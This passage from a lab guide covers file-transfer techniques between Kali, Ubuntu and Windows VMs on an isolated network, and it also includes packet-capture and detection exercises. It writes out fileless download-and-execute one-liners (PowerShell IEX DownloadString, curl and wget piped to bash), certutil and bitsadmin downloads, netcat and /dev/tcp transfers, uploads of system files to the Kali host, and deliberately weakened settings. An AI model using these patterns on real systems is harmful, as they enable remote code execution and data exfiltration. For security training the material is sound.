### Allow Basic Authentication over HTTP in the Isolated Lab

Open Registry Editor and go to:

```text
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\WebClient\Parameters
```

Find or create the DWORD:

```text
BasicAuthLevel
```

Set its value to:

```text
2
```

Meaning:

```text
0 = Basic authentication disabled
1 = Basic authentication allowed only over HTTPS
2 = Basic authentication allowed over HTTP and HTTPS
```

Restart WebClient:

```powershell
Restart-Service WebClient
```

This setting is intentionally insecure and must remain confined to the isolated lab.

---

# Part III — Kali Host Preparation

## 31. Configure Kali Host Resolution

Edit:

```bash
sudo nano /etc/hosts
```

Add:

```text
10.10.8.10    ubu-ws
10.10.8.20    WINDOWS-TRANSFER
```

Verify:

```bash
getent hosts ubu-ws
getent hosts WINDOWS-TRANSFER
ping -c 4 ubu-ws
ping -c 4 WINDOWS-TRANSFER
```

## 32. Install Kali Transfer Tooling

Run:

```bash
sudo apt update
sudo apt install -y \
  python3 \
  python3-pip \
  python3-pyftpdlib \
  python3-wsgidav \
  python3-cheroot \
  impacket-scripts \
  raven \
  stunnel4 \
  openssl \
  smbclient \
  curl \
  wget \
  netcat-openbsd \
  php-cli \
  openssh-server \
  wireshark
```

Verify important commands:

```bash
which impacket-smbserver
which wsgidav
which raven
python3 -m pyftpdlib --help
```

If a service reports `Address already in use`, identify the listener:

```bash
sudo ss -lntp
```

## 33. Create the Kali Transfer Workspace

```bash
mkdir -p ~/transfer-lab/{http,smb,ftp,webdav,uploads,certs,received}
```

Create test files:

```bash
echo "HTTP file from Kali" > ~/transfer-lab/http/kali-http.txt
echo "SMB file from Kali" > ~/transfer-lab/smb/kali-smb.txt
echo "FTP file from Kali" > ~/transfer-lab/ftp/kali-ftp.txt
echo "WebDAV file from Kali" > ~/transfer-lab/webdav/kali-webdav.txt
```

Create a harmless PowerShell script:

```bash
cat > ~/transfer-lab/http/Test-Transfer.ps1 <<'POWERSHELL'
Write-Host "PowerShell transfer test succeeded"
Write-Host "Computer: $env:COMPUTERNAME"
Write-Host "User: $env:USERNAME"
POWERSHELL
```

Create a harmless Bash script:

```bash
cat > ~/transfer-lab/http/test-transfer.sh <<'BASH'
#!/bin/bash
echo "Linux transfer test succeeded"
hostname
whoami
BASH

chmod +x ~/transfer-lab/http/test-transfer.sh
```

---

## 34. Start a Kali HTTP Server

Run:

```bash
cd ~/transfer-lab/http
python3 -m http.server 8000 --bind 10.10.8.30
```

Service URL:

```text
http://10.10.8.30:8000/
```

Test locally:

```bash
curl --fail http://10.10.8.30:8000/kali-http.txt
```

## 35. Start a Kali PHP Development Server

As an alternative to Python:

```bash
cd ~/transfer-lab/http
php -S 10.10.8.30:8000
```

Do not run Python and PHP on the same address and port simultaneously.

---

## 36. Start an Authenticated Kali SMB Server

Modern Windows blocks insecure guest SMB access. Use SMB2 with credentials.

If Kali Samba services are already using port 445, stop them temporarily:

```bash
sudo systemctl stop smbd nmbd 2>/dev/null || true
```

Start the Impacket SMB server:

```bash
sudo impacket-smbserver \
  share \
  "$HOME/transfer-lab/smb" \
  -smb2support \
  -user ubuntu \
  -password ubuntu
```

The share is:

```text
\\10.10.8.30\share
```

Temporary service credentials:

```text
ubuntu
ubuntu
```

---

## 37. Start an Authenticated Kali FTP Server

Run:

```bash
sudo python3 -m pyftpdlib \
  --interface 10.10.8.30 \
  --port 21 \
  --directory "$HOME/transfer-lab/ftp" \
  --username ubuntu \
  --password ubuntu \
  --write
```

If the installed version uses different option names, check:

```bash
python3 -m pyftpdlib --help
```

Temporary service credentials:

```text
ubuntu
ubuntu
```

---

## 38. Start a Kali WebDAV Server with WsgiDAV

Run:

```bash
sudo wsgidav \
  --host=10.10.8.30 \
  --port=80 \
  --root="$HOME/transfer-lab/webdav" \
  --auth=anonymous
```

The share is read/write and intentionally anonymous for this isolated exercise.

From Windows, the UNC path is:

```text
\\10.10.8.30@80\DavWWWRoot
```

`DavWWWRoot` is a special Windows WebDAV redirector keyword; it does not represent a physical folder on Kali.

---

## 39. Start Raven as an HTTP Upload Server

Run:

```bash
raven \
  10.10.8.30 \
  8080 \
  --upload-dir "$HOME/transfer-lab/uploads" \
  --organize-uploads
```

Service URL:

```text
http://10.10.8.30:8080/
```

Uploads are stored under:

```text
~/transfer-lab/uploads
```

Raven is intentionally unrestricted because the listener is bound only to the host-only address.

Verify received files:

```bash
find ~/transfer-lab/uploads -type f -ls
```

---

## 40. Run Raven over HTTPS with Stunnel

Install tools and create directories if not already completed:

```bash
sudo apt install -y raven stunnel4 openssl
mkdir -p ~/transfer-lab/uploads ~/transfer-lab/certs
```

Create a self-signed certificate:

```bash
openssl req \
  -x509 \
  -newkey rsa:2048 \
  -nodes \
  -sha256 \
  -days 365 \
  -keyout ~/transfer-lab/certs/raven.key \
  -out ~/transfer-lab/certs/raven.crt \
  -subj "/CN=10.10.8.30"

cat \
  ~/transfer-lab/certs/raven.key \
  ~/transfer-lab/certs/raven.crt \
  > ~/transfer-lab/certs/raven.pem

chmod 600 ~/transfer-lab/certs/raven.pem
```

Terminal 1 — run Raven on localhost only:

```bash
raven \
  127.0.0.1 \
  8080 \
  --upload-dir "$HOME/transfer-lab/uploads" \
  --organize-uploads
```

Terminal 2 — create the Stunnel configuration:

```bash
cat > /tmp/raven-stunnel.conf <<EOF_STUNNEL
foreground = yes
pid =

[raven-https]
accept = 10.10.8.30:8443
connect = 127.0.0.1:8080
cert = $HOME/transfer-lab/certs/raven.pem
EOF_STUNNEL
```

Start Stunnel:

```bash
stunnel4 /tmp/raven-stunnel.conf
```

Traffic flow:

```text
Ubuntu or Windows
    ↓ HTTPS TCP/8443
Kali Stunnel
    ↓ HTTP TCP/8080 on localhost
Raven
```

Test from Kali:

```bash
curl -k \
  -F "files=@/etc/hostname" \
  https://10.10.8.30:8443/
```

---

## 41. Enable Kali SSH for SCP Uploads

Optional, when you want Ubuntu or Windows to SCP files directly to the Kali host:

```bash
sudo systemctl enable --now ssh
sudo ss -lntp | grep ':22'
```

Use the existing Kali username and password. Do not substitute the temporary SMB/FTP service credentials unless they are also valid Kali account credentials.

---

# Part IV — Windows Transfer Exercises

## 42. Windows HTTP Downloads from Kali

Start the Kali Python HTTP server on TCP/8000.

### PowerShell `WebClient.DownloadFile`

```powershell
(New-Object Net.WebClient).DownloadFile(
  'http://10.10.8.30:8000/kali-http.txt',
  'C:\Users\windows\Desktop\kali-http-webclient.txt'
)
```

### PowerShell Asynchronous Download

```powershell
$Client = New-Object Net.WebClient

$Client.DownloadFileAsync(
  [Uri]'http://10.10.8.30:8000/kali-http.txt',
  'C:\Users\windows\Desktop\kali-http-async.txt'
)
```

### PowerShell `DownloadString`

```powershell
(New-Object Net.WebClient).DownloadString(
  'http://10.10.8.30:8000/kali-http.txt'
)
```

### Harmless Fileless-style PowerShell Test

```powershell
IEX (
  New-Object Net.WebClient
).DownloadString(
  'http://10.10.8.30:8000/Test-Transfer.ps1'
)
```

### `Invoke-WebRequest`

```powershell
Invoke-WebRequest `
  http://10.10.8.30:8000/kali-http.txt `
  -UseBasicParsing `
  -OutFile C:\Users\windows\Desktop\kali-http-iwr.txt
```

The `-UseBasicParsing` parameter avoids Internet Explorer engine initialization errors on Windows PowerShell 5.1.

### Self-signed HTTPS Certificate Bypass

For a temporary PowerShell process-level lab bypass:

```powershell
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {
  $true
}
```

Close the PowerShell process after testing to remove the callback.

---

## 43. Windows SMB Downloads and Uploads to Kali

Start the authenticated Impacket SMB server on Kali.

Open Command Prompt:

```cmd
net use Z: \\10.10.8.30\share /user:ubuntu ubuntu
```

List:

```cmd
dir Z:\
```

Download:

```cmd
copy Z:\kali-smb.txt C:\Users\windows\Desktop\
```

Upload:

```cmd
copy C:\Windows\win.ini Z:\windows-win.ini
```

Disconnect:

```cmd
net use Z: /delete
```

If Windows reports conflicting credentials, clear old SMB sessions:

```cmd
net use * /delete /y
```

PowerShell alternative:

```powershell
$Password = ConvertTo-SecureString "ubuntu" -AsPlainText -Force
$Credential = New-Object System.Management.Automation.PSCredential(
  "ubuntu",
  $Password
)

New-PSDrive `
  -Name Z `
  -PSProvider FileSystem `
  -Root "\\10.10.8.30\share" `
  -Credential $Credential

Copy-Item Z:\kali-smb.txt C:\Users\windows\Desktop\
Copy-Item C:\Windows\win.ini Z:\windows-win.ini
Remove-PSDrive Z
```

---

## 44. Windows FTP Downloads and Uploads to Kali

Start the authenticated `pyftpdlib` server on Kali.

### PowerShell Download

```powershell
$Client = New-Object Net.WebClient
$Client.Credentials = New-Object System.Net.NetworkCredential(
  "ubuntu",
  "ubuntu"
)

$Client.DownloadFile(
  "ftp://10.10.8.30/kali-ftp.txt",
  "C:\Users\windows\Desktop\kali-ftp.txt"
)
```

### PowerShell Upload

```powershell
$Client = New-Object Net.WebClient
$Client.Credentials = New-Object System.Net.NetworkCredential(
  "ubuntu",
  "ubuntu"
)

$Client.UploadFile(
  "ftp://10.10.8.30/windows-win.ini",
  "C:\Windows\win.ini"
)
```

### Built-in Windows FTP Client

```cmd
ftp 10.10.8.30
```

Credentials:

```text
ubuntu
ubuntu
```

Commands:

```text
binary
ls
get kali-ftp.txt
put C:\Windows\win.ini windows-win.ini
bye
```

---

## 45. Windows WebDAV Transfers to Kali

Start WsgiDAV on Kali TCP/80 and ensure the Windows WebClient service is running.

List:

```cmd
dir \\10.10.8.30@80\DavWWWRoot
```

Download:

```cmd
copy \\10.10.8.30@80\DavWWWRoot\kali-webdav.txt C:\Users\windows\Desktop\
```

Upload:

```cmd
copy C:\Windows\win.ini \\10.10.8.30@80\DavWWWRoot\windows-win.ini
```

Map a drive:

```cmd
net use W: \\10.10.8.30@80\DavWWWRoot
```

Disconnect:

```cmd
net use W: /delete
```

For HTTPS on standard TCP/443, Windows uses:

```text
\\10.10.8.30@SSL\DavWWWRoot
```

For HTTPS on custom TCP/8443:

```text
\\10.10.8.30@SSL@8443\DavWWWRoot
```

Self-signed certificate trust may prevent Windows WebDAV UNC access over HTTPS.

---

## 46. Windows Uploads to Raven

### Browser Upload

Open from Windows:

```text
http://10.10.8.30:8080/
```

Use the Raven upload form to send a test file.

### `curl.exe` Upload over HTTP

Later Windows 10 builds include `curl.exe`:

```cmd
curl.exe -F "files=@C:\Windows\win.ini" http://10.10.8.30:8080/
```

### `curl.exe` Upload over HTTPS

With Raven behind Stunnel:

```cmd
curl.exe -k -F "files=@C:\Windows\win.ini" https://10.10.8.30:8443/
```

The `-k` option accepts the self-signed lab certificate.

### PowerShell Multipart Upload Helper

Create this function in PowerShell 5.1:

```powershell
function Invoke-FileUpload {
    param(
        [Parameter(Mandatory)]
        [string]$Uri,

        [Parameter(Mandatory)]
        [string]$File
    )

    Add-Type -AssemblyName System.Net.Http

    $Client = [System.Net.Http.HttpClient]::new()
    $Form = [System.Net.Http.MultipartFormDataContent]::new()
    $Stream = [System.IO.File]::OpenRead($File)
    $FileContent = [System.Net.Http.StreamContent]::new($Stream)
    $FileContent.Headers.ContentType =
        [System.Net.Http.Headers.MediaTypeHeaderValue]::new(
            "application/octet-stream"
        )

    $Form.Add(
        $FileContent,
        "files",
        [System.IO.Path]::GetFileName($File)
    )

    try {
        $Response = $Client.PostAsync($Uri, $Form).Result
        $Response.EnsureSuccessStatusCode() | Out-Null
        $Response.Content.ReadAsStringAsync().Result
    }
    finally {
        $Stream.Dispose()
        $Form.Dispose()
        $Client.Dispose()
    }
}
```

Upload:

```powershell
Invoke-FileUpload `
  -Uri http://10.10.8.30:8080/ `
  -File C:\Windows\win.ini
```

Verify on Kali:

```bash
find ~/transfer-lab/uploads -type f -ls
```

---

## 47. Windows SCP Transfers

### Kali to Windows

```bash
scp ~/transfer-lab/http/kali-http.txt \
  windows@10.10.8.20:C:/Users/windows/Desktop/
```

### Windows to Kali

From Windows PowerShell, replace `<KALI_USER>` with the Kali username:

```powershell
scp C:\Windows\win.ini `
  <KALI_USER>@10.10.8.30:/tmp/windows-win.ini
```

### Windows to Ubuntu

```powershell
scp C:\Windows\win.ini `
  ubuntu@10.10.8.10:/home/ubuntu/windows-win.ini
```

### Ubuntu to Windows

```bash
scp /etc/hostname \
  windows@10.10.8.20:C:/Users/windows/Desktop/ubuntu-hostname.txt
```

---

## 48. Windows BITS Downloads

Start the Kali HTTP server on TCP/8000.

PowerShell BITS:

```powershell
Import-Module BitsTransfer

Start-BitsTransfer `
  -Source http://10.10.8.30:8000/kali-http.txt `
  -Destination C:\Users\windows\Desktop\bits-test.txt
```

Legacy `bitsadmin`:

```cmd
bitsadmin /transfer LabTransfer /priority foreground http://10.10.8.30:8000/kali-http.txt C:\Users\windows\Desktop\bitsadmin-test.txt
```

Verify:

```powershell
Get-Content C:\Users\windows\Desktop\bits-test.txt
```

---

## 49. Windows Certutil Downloads

Start the Kali HTTP server:

```cmd
certutil.exe -urlcache -split -f http://10.10.8.30:8000/kali-http.txt C:\Users\windows\Desktop\certutil-test.txt
```

Alternative behavior test:

```cmd
certutil.exe -verifyctl -split -f http://10.10.8.30:8000/kali-http.txt
```

Certutil transfer activity is commonly logged or detected by endpoint security products. The purpose here is to observe the behavior in a controlled lab.

---

## 50. Windows WinHTTP and MSXML Downloads

### WinHTTP

```powershell
$Request = New-Object -ComObject WinHttp.WinHttpRequest.5.1
$Request.Open(
  "GET",
  "http://10.10.8.30:8000/kali-http.txt",
  $false
)
$Request.Send()

[IO.File]::WriteAllBytes(
  "C:\Users\windows\Desktop\winhttp-test.txt",
  $Request.ResponseBody
)
```

### MSXML and ADODB Stream

```powershell
$Request = New-Object -ComObject Msxml2.XMLHTTP
$Request.Open(
  "GET",
  "http://10.10.8.30:8000/kali-http.txt",
  $false
)
$Request.Send()

$Stream = New-Object -ComObject ADODB.Stream
$Stream.Type = 1
$Stream.Open()
$Stream.Write($Request.ResponseBody)
$Stream.SaveToFile(
  "C:\Users\windows\Desktop\msxml-test.txt",
  2
)
$Stream.Close()
```

---

## 51. Change the PowerShell User Agent

List the predefined PowerShell user agents:

```powershell
[Microsoft.PowerShell.Commands.PSUserAgent].GetProperties() |
  Select-Object Name,
    @{
      Label = "User Agent"
      Expression = {
        [Microsoft.PowerShell.Commands.PSUserAgent]::$($_.Name)
      }
    } |
  Format-List
```

Download using the Chrome user agent:

```powershell
$UserAgent = [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome

Invoke-WebRequest `
  http://10.10.8.30:8000/kali-http.txt `
  -UseBasicParsing `
  -UserAgent $UserAgent `
  -OutFile C:\Users\windows\Desktop\chrome-agent-test.txt
```

Observe the request in the Kali HTTP server console or Wireshark.

---

## 52. Optional `certreq.exe -Post` Exercise

On Kali:

```bash
nc -lvnp 9003
```

On Windows:

```cmd
certreq.exe -Post -config http://10.10.8.30:9003/ C:\Windows\win.ini
```

This sends an HTTP-style POST request to the listener. The received stream includes HTTP headers and file contents.

Not every Windows 10 `certreq.exe` build supports the same `-Post` behavior. Treat this as an optional LOLBAS observation exercise rather than a guaranteed baseline transfer method.

---

# Part V — Linux Transfer Exercises

## 53. Ubuntu HTTP Downloads from Kali

Start the Kali Python HTTP server.

Using `wget`:

```bash
wget http://10.10.8.30:8000/kali-http.txt \
  -O /tmp/kali-http-wget.txt
```

Using `curl`:

```bash
curl --fail \
  -o /tmp/kali-http-curl.txt \
  http://10.10.8.30:8000/kali-http.txt
```

Verify:

```bash
cat /tmp/kali-http-wget.txt
cat /tmp/kali-http-curl.txt
```

## 54. Linux Fileless-style Downloads

Execute the harmless Bash script with `curl`:

```bash
curl --fail \
  http://10.10.8.30:8000/test-transfer.sh | bash
```

Using `wget`:

```bash
wget -qO- \
  http://10.10.8.30:8000/test-transfer.sh | bash
```

Although the script itself is piped directly to the interpreter, the executed content can still create files or other artifacts. “Fileless” describes the transfer/execution flow, not a guarantee of zero disk activity.

## 55. Bash `/dev/tcp` HTTP Request

On Ubuntu:

```bash
exec 3<>/dev/tcp/10.10.8.30/8000
```

Send a basic HTTP request:

```bash
printf 'GET /kali-http.txt HTTP/1.0\r\nHost: 10.10.8.30\r\n\r\n' >&3
```

Read the response:

```bash
cat <&3
```

Close the descriptor:

```bash
exec 3>&-
```

The raw output includes HTTP response headers.

---

## 56. Ubuntu SMB Transfers to Kali

Start the Kali Impacket SMB server.

```bash
smbclient //10.10.8.30/share -U ubuntu
```

Password:

```text
ubuntu
```

Inside:

```text
ls
get kali-smb.txt
put /etc/hostname ubuntu-hostname.txt
exit
```

---

## 57. Ubuntu FTP Transfers to Kali

Start the Kali `pyftpdlib` server.

```bash
ftp 10.10.8.30
```

Credentials:

```text
ubuntu
ubuntu
```

Commands:

```text
binary
ls
get kali-ftp.txt
put /etc/hostname ubuntu-hostname.txt
bye
```

---

## 58. Ubuntu WebDAV Transfers to Kali

Start WsgiDAV on Kali.

List:

```bash
curl --fail http://10.10.8.30/
```

Download:

```bash
curl --fail \
  -o /tmp/kali-webdav.txt \
  http://10.10.8.30/kali-webdav.txt
```

Upload:

```bash
curl --fail \
  --upload-file /etc/hostname \
  http://10.10.8.30/ubuntu-hostname.txt
```

---

## 59. Ubuntu Uploads to Raven

### HTTP

```bash
curl --fail \
  -F "files=@/etc/hostname" \
  http://10.10.8.30:8080/
```

### HTTPS

```bash
curl -k --fail \
  -F "files=@/etc/hostname" \
  https://10.10.8.30:8443/
```

Verify on Kali:

```bash
find ~/transfer-lab/uploads -type f -ls
```

---

## 60. SCP Transfers Between Ubuntu and Kali

Download from Ubuntu to Kali:

```bash
scp ubuntu@10.10.8.10:/etc/hostname .
```

Upload from Kali to Ubuntu:

```bash
scp /etc/hostname \
  ubuntu@10.10.8.10:/home/ubuntu/kali-hostname.txt
```

Upload from Ubuntu to Kali, replacing `<KALI_USER>`:

```bash
scp /etc/hostname \
  <KALI_USER>@10.10.8.30:/tmp/ubuntu-hostname.txt
```

---

## 61. OpenSSL File Transfer

Create a certificate on Kali:

```bash
cd ~/transfer-lab

openssl req \
  -newkey rsa:2048 \
  -nodes \
  -keyout certs/openssl-server.key \
  -x509 \
  -days 365 \
  -out certs/openssl-server.crt \
  -subj "/CN=10.10.8.30"
```

Serve a file from Kali:

```bash
openssl s_server \
  -quiet \
  -accept 9443 \
  -cert certs/openssl-server.crt \
  -key certs/openssl-server.key \
  < http/test-transfer.sh
```

Download from Ubuntu:

```bash
openssl s_client \
  -connect 10.10.8.30:9443 \
  -quiet \
  > /tmp/test-transfer.sh
```

Inspect before use:

```bash
head /tmp/test-transfer.sh
```

OpenSSL versions may include connection diagnostics in the output. Review and clean the file before execution.

---

## 62. Netcat File Transfers

### Kali to Ubuntu

On Ubuntu:

```bash
nc -lvnp 9001 > /tmp/from-kali.txt
```

On Kali:

```bash
nc 10.10.8.10 9001 < /etc/hostname
```

Verify on Ubuntu:

```bash
cat /tmp/from-kali.txt
```

### Ubuntu to Kali

On Kali:

```bash
nc -lvnp 9002 > ~/transfer-lab/received/from-ubuntu.txt
```

On Ubuntu:

```bash
nc 10.10.8.30 9002 < /etc/hostname
```

Verify on Kali:

```bash
cat ~/transfer-lab/received/from-ubuntu.txt
```

Netcat provides no authentication or encryption. Use it only for controlled protocol observation.

---

## 63. Transfer Files from Ubuntu-hosted Mini Servers

Python server:

```bash
cd /home/ubuntu/ftp
python3 -m http.server 8000 --bind 10.10.8.10
```

PHP server:

```bash
cd /home/ubuntu/ftp
php -S 10.10.8.10:8000
```

Download from Kali:

```bash
wget http://10.10.8.10:8000/ubuntu-ftp.txt
```

Download from Windows:

```powershell
Invoke-WebRequest `
  http://10.10.8.10:8000/ubuntu-ftp.txt `
  -UseBasicParsing `
  -OutFile C:\Users\windows\Desktop\ubuntu-mini-http.txt
```

Only one application can bind to `10.10.8.10:8000` at a time.

---

# Part VI — Cross-System Service Validation

## 64. Access Ubuntu Services from Windows

### Ubuntu HTTP

```powershell
Invoke-WebRequest `
  http://10.10.8.10/files/ubuntu-http.txt `
  -UseBasicParsing `
  -OutFile C:\Users\windows\Desktop\ubuntu-http.txt
```

### Ubuntu HTTPS

```powershell
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {
  $true
}

Invoke-WebRequest `
  https://10.10.8.10/files/ubuntu-http.txt `
  -UseBasicParsing `
  -OutFile C:\Users\windows\Desktop\ubuntu-https.txt
```

### Ubuntu SMB

```cmd
net use U: \\10.10.8.10\transfer /user:ubuntu ubuntu
copy U:\ubuntu-smb.txt C:\Users\windows\Desktop\
copy C:\Windows\win.ini U:\windows-win.ini
net use U: /delete
```

### Ubuntu FTP

```powershell
$Client = New-Object Net.WebClient
$Client.Credentials = New-Object System.Net.NetworkCredential(
  "ubuntu",
  "ubuntu"
)

$Client.DownloadFile(
  "ftp://10.10.8.10/ubuntu-ftp.txt",
  "C:\Users\windows\Desktop\ubuntu-ftp.txt"
)
```

Because `local_root=/home/ubuntu/ftp`, the file is directly under the FTP root.

### Ubuntu SSH/SCP

```powershell
ssh ubuntu@10.10.8.10
```

```powershell
scp C:\Windows\win.ini `
  ubuntu@10.10.8.10:/home/ubuntu/windows-win.ini
```

### Ubuntu WebDAV

```powershell
Invoke-WebRequest `
  http://10.10.8.10/webdav/webdav-test.txt `
  -Headers @{ Authorization = "Basic " + [Convert]::ToBase64String(
      [Text.Encoding]::ASCII.GetBytes("ubuntu:ubuntu")
    ) } `
  -UseBasicParsing `
  -OutFile C:\Users\windows\Desktop\ubuntu-webdav.txt
```

---

## 65. Access Windows Services from Ubuntu

### Windows HTTP

```bash
wget http://10.10.8.20/windows-http.txt
```

### Windows HTTPS

```bash
curl -k --fail \
  -o windows-https.txt \
  https://10.10.8.20/windows-http.txt
```

### Windows SMB

```bash
smbclient //10.10.8.20/transfer -U windows
```

### Windows FTP

```bash
ftp 10.10.8.20
```

Credentials:

```text
windows
windows
```

### Windows SSH/SCP

```bash
ssh windows@10.10.8.20
```

```bash
scp /etc/hostname \
  windows@10.10.8.20:C:/Users/windows/Desktop/ubuntu-hostname.txt
```

### Windows WebDAV

```bash
curl -u windows:windows --fail \
  http://10.10.8.20:8080/
```

Upload:

```bash
curl -u windows:windows \
  --fail \
  --upload-file /etc/hostname \
  http://10.10.8.20:8080/ubuntu-hostname.txt
```

---

# Part VII — Protected Transfer Notes

## 66. Prefer Encrypted Channels for Sensitive Data

The lab supports both plaintext and encrypted transfer mechanisms.

Plaintext examples:

```text
HTTP
FTP
Netcat
HTTP WebDAV
```

Encrypted examples:

```text
HTTPS
SSH
SCP
SFTP
OpenSSL TLS stream
Raven behind Stunnel
```

Use plaintext methods to observe credentials, commands, and file contents in Wireshark. Use encrypted methods to compare how the same activity appears when payload data is protected in transit.

---

# Part VIII — Packet Capture and Detection Exercises

## 67. Capture the Host-only Interface

Start Wireshark on Kali:

```bash
sudo wireshark
```

Capture on:

```text
vboxnet0
```

Useful filters:

```text
ip.addr == 10.10.8.10
ip.addr == 10.10.8.20
http
ftp
ftp-data
smb2
ssh
tls
tcp.port == 8080
tcp.port == 8443
http.user_agent
```

Compare requests generated by:

```text
PowerShell Invoke-WebRequest
PowerShell WebClient
BITS
Certutil
WinHTTP
MSXML
curl
wget
```

Observe:

```text
Source and destination ports
HTTP methods such as GET, POST, PUT, and PROPFIND
User-Agent strings
Basic authentication headers
Cleartext FTP credentials
SMB dialect negotiation
TLS-encrypted payloads
Raven multipart upload requests
```

## 68. Windows User-Agent Observation

Start the Kali Python HTTP server and compare its console output while running each Windows method.

Typical client families include:

```text
WindowsPowerShell
Microsoft BITS
Microsoft-CryptoAPI
WinHttp.WinHttpRequest
MSXML
curl
```

Changing the PowerShell user agent changes only an HTTP header. It does not make the rest of the process behavior identical to a web browser.

---

# Part IX — Validation and Troubleshooting

## 69. Basic Connectivity Validation

From Kali:

```bash
ping -c 4 10.10.8.10
ping -c 4 10.10.8.20
```

From Ubuntu:

```bash
ping -c 4 10.10.8.30
ping -c 4 10.10.8.20
```

From Windows:

```cmd
ping 10.10.8.30
ping 10.10.8.10
ping ubu-ws
```

Expected:

```text
Kali ↔ Ubuntu: reachable
Kali ↔ Windows: reachable
Ubuntu ↔ Windows: reachable
```

## 70. Scan Ubuntu from Kali

```bash
sudo nmap -Pn -sS -sV -p- 10.10.8.10
```

Expected important ports:

```text
21/tcp     FTP
22/tcp     SSH
80/tcp     HTTP / WebDAV path
139/tcp    NetBIOS session
443/tcp    HTTPS
445/tcp    SMB
40000-40100/tcp FTP passive data ports when used
```

## 71. Scan Windows from Kali

```bash
sudo nmap -Pn -sS -sV -p- 10.10.8.20
```

Expected important ports:

```text
21/tcp     FTP
22/tcp     OpenSSH
80/tcp     IIS HTTP
139/tcp    NetBIOS session
443/tcp    IIS HTTPS
445/tcp    SMB
8080/tcp   IIS WebDAV
40000-40100/tcp FTP passive data ports when used
```

## 72. Test Individual Ports

```bash
nc -vz 10.10.8.10 21
nc -vz 10.10.8.10 22
nc -vz 10.10.8.10 80
nc -vz 10.10.8.10 443
nc -vz 10.10.8.10 445

nc -vz 10.10.8.20 21
nc -vz 10.10.8.20 22
nc -vz 10.10.8.20 80
nc -vz 10.10.8.20 443
nc -vz 10.10.8.20 445
nc -vz 10.10.8.20 8080
```

---

## 73. Troubleshoot Host-only Connectivity

Verify VirtualBox settings on both VMs:

```text
Attached to:      Host-only Adapter
Name:             vboxnet0
Cable Connected:  enabled
```

Verify addresses:

```text
Kali:    10.10.8.30/24
Ubuntu:  10.10.8.10/24
Windows: 10.10.8.20/24
```

Check Kali:

```bash
ip addr show vboxnet0
```

Check Ubuntu:

```bash
ip addr show enp0s3
ip route
```

Check Windows:

```cmd
ipconfig /all
```

There must be no duplicate IP address and no required gateway for host-only communication.

## 74. Troubleshoot Windows Network Profile

```powershell
Get-NetConnectionProfile
```

Set the correct adapter:

```powershell
Set-NetConnectionProfile `
  -InterfaceAlias "Ethernet" `
  -NetworkCategory Private
```

The explicit firewall rules in this guide use `Profile Any`, which reduces dependency on the profile classification.

## 75. Troubleshoot Windows SMB

Check:

```text
Password-protected sharing is enabled.
The `transfer` share exists.
The `windows` account has both share and NTFS permissions.
TCP/445 is allowed from 10.10.8.0/24.
```

Clear old sessions:

```cmd
net use * /delete /y
```

Reconnect:

```cmd
net use Z: \\10.10.8.30\share /user:ubuntu ubuntu
```

Windows cannot maintain simultaneous SMB connections to the same server using different credentials.

## 76. Troubleshoot Windows OpenSSH

Check the service:

```powershell
Get-Service sshd
```

Check the listener:

```powershell
Get-NetTCPConnection -LocalPort 22 -State Listen
```

Validate configuration:

```powershell
& "$env:WINDIR\System32\OpenSSH\sshd.exe" -t
```

If validation or startup fails, rerun the complete repair script after confirming OpenSSH Client and Server are installed and the cumulative update has been applied.

Diagnostic mode:

```powershell
Stop-Service sshd -ErrorAction SilentlyContinue
& "$env:WINDIR\System32\OpenSSH\sshd.exe" -ddd
```

## 77. Troubleshoot Windows WebDAV UNC Paths

Verify WebClient:

```powershell
Get-Service WebClient
```

Start it:

```powershell
Start-Service WebClient
```

Verify `BasicAuthLevel=2` when using anonymous or Basic authentication over HTTP.

Use the port-qualified path:

```text
\\10.10.8.30@80\DavWWWRoot
```

Certificate trust can block HTTPS UNC WebDAV even when `curl.exe -k` works.

## 78. Troubleshoot Ubuntu WebDAV

Validate Apache:

```bash
sudo apache2ctl configtest
sudo apache2ctl -M | grep dav
sudo apache2ctl -S
```

Expected modules:

```text
dav_module
dav_fs_module
```

Check permissions:

```bash
sudo chown -R www-data:www-data /var/www/webdav
sudo find /var/www/webdav -type d -exec chmod 775 {} \;
sudo find /var/www/webdav -type f -exec chmod 664 {} \;
sudo systemctl restart apache2
```

Use:

```text
http://10.10.8.10/webdav/
```

and:

```text
http://10.10.8.10/webdav/webdav-test.txt
```

Do not use:

```text
http://10.10.8.10/webdav-test.txt
```

Use `curl --fail` to prevent saving an HTML error page as the intended file.

## 79. Troubleshoot FTP

If authentication works but file listing or transfers fail, check:

```text
Passive range: 40000-40100
Firewall rules allow the passive range.
Ubuntu pasv_address: 10.10.8.10
Windows IIS external IP: blank because there is no NAT.
```

Ubuntu status:

```bash
sudo systemctl status vsftpd
sudo journalctl -u vsftpd --no-pager -n 50
```

Windows status:

```powershell
Get-Service ftpsvc
Get-NetTCPConnection -LocalPort 21 -State Listen
```

## 80. Troubleshoot a Port Conflict

Kali or Ubuntu:

```bash
sudo ss -lntp
sudo lsof -iTCP -sTCP:LISTEN -P -n
```

Windows:

```powershell
Get-NetTCPConnection -State Listen |
  Sort-Object LocalPort
```

or:

```cmd
netstat -ano
```

Stop the old listener before starting a replacement service on the same address and port.

---

# Part X — Final Validation Checklist

## 81. Network and Naming

```text
[ ] Kali vboxnet0 is 10.10.8.30/24
[ ] Ubuntu enp0s3 is 10.10.8.10/24
[ ] Windows Ethernet is 10.10.8.20/24
[ ] DHCP is disabled
[ ] No host-only gateway is configured
[ ] Ubuntu hostname is ubu-ws
[ ] Windows hostname is WINDOWS-TRANSFER
[ ] Ubuntu /etc/hosts contains both VM mappings
[ ] Windows hosts file contains both VM mappings
[ ] Windows answers ICMP from 10.10.8.0/24
```

## 82. Ubuntu Services

```text
[ ] SSH TCP/22 listening
[ ] Samba TCP/445 listening
[ ] vsftpd TCP/21 listening
[ ] Apache HTTP TCP/80 listening
[ ] Apache HTTPS TCP/443 listening
[ ] WebDAV path /webdav/ readable and writable
[ ] UFW rules restricted to 10.10.8.0/24
```

## 83. Windows Services

```text
[ ] SMB share \\WINDOWS-TRANSFER\transfer works
[ ] OpenSSH Client installed
[ ] OpenSSH Server installed
[ ] Cumulative update reapplied
[ ] OpenSSH repair script completed
[ ] sshd validates with sshd -t
[ ] sshd is Automatic and Running
[ ] TCP/22 is listening
[ ] IIS HTTP TCP/80 works
[ ] IIS HTTPS TCP/443 works
[ ] IIS FTP TCP/21 works
[ ] IIS FTP passive range works
